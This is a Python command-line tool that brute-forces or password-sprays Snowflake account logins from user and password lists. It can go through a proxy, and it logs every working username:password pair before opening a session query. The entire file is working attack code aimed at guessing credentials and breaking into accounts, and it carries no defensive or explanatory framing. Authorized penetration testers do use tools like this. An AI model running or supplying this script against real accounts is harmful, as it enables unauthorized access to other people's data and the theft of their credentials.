import snowflake.connector
import coloredlogs, logging
import argparse

def read_file(filename):
    try:
        return [l.strip() for l in open(filename).readlines()]
    except Exception as e:
        logging.fatal(f'Cannot open file {filename}: {e}')
        exit(-1)

def brute_users(account, users, passwords, verbose=False, proxy=None):
    success_count = 0
    fail_count = 0

    # Configure proxy if provided
    connection_params = {"account": account}
    if proxy:
        connection_params["proxy_host"] = proxy.split(":")[1].replace("//", "")
        connection_params["proxy_port"] = int(proxy.split(":")[2])

    for user in users:
        for password in passwords:
            try:
                con = snowflake.connector.connect(
                    user=user,
                    password=password,
                    **connection_params
                )
                logging.info(f"LOGIN SUCCESS: {user}:{password}")
                logging.info(con.cursor().execute("SELECT CURRENT_SESSION();").fetchone())
                success_count += 1
            except snowflake.connector.errors.DatabaseError:
                fail_count += 1
                if verbose:
                    logging.error(f"FAILED: {user}:{password}")

    logging.info(f"Summary: {success_count} successes, {fail_count} failures")

logger = logging.getLogger(__name__)
coloredlogs.install(level='INFO', logger=logger)

parser = argparse.ArgumentParser()
parser.add_argument('-v', '--verbose', help='Show failed attempts', action='store_true')
parser.add_argument('-a', '--account', help='Snowflake Account', required=True)
parser.add_argument('--proxy', help='Proxy URL (e.g., http://127.0.0.1:8080)', required=False)

subparsers = parser.add_subparsers(dest='subcommand', required=True)
sprayparser = subparsers.add_parser('spray', help='Password spraying')
bruteparser = subparsers.add_parser('brute', help='Brute force single user')

sprayparser.add_argument('user_file', help='Path to usernames file')
sprayparser.add_argument('-p', '--password', help='Password to test', required=True)
bruteparser.add_argument('password_file', help='Path to passwords file')
bruteparser.add_argument('-u', '--user', help='Username to test', required=True)

args = parser.parse_args()

if args.subcommand == 'brute':
    brute_users(args.account, [args.user], read_file(args.password_file), args.verbose, args.proxy)
elif args.subcommand == 'spray':
    brute_users(args.account, read_file(args.user_file), [args.password], args.verbose, args.proxy)
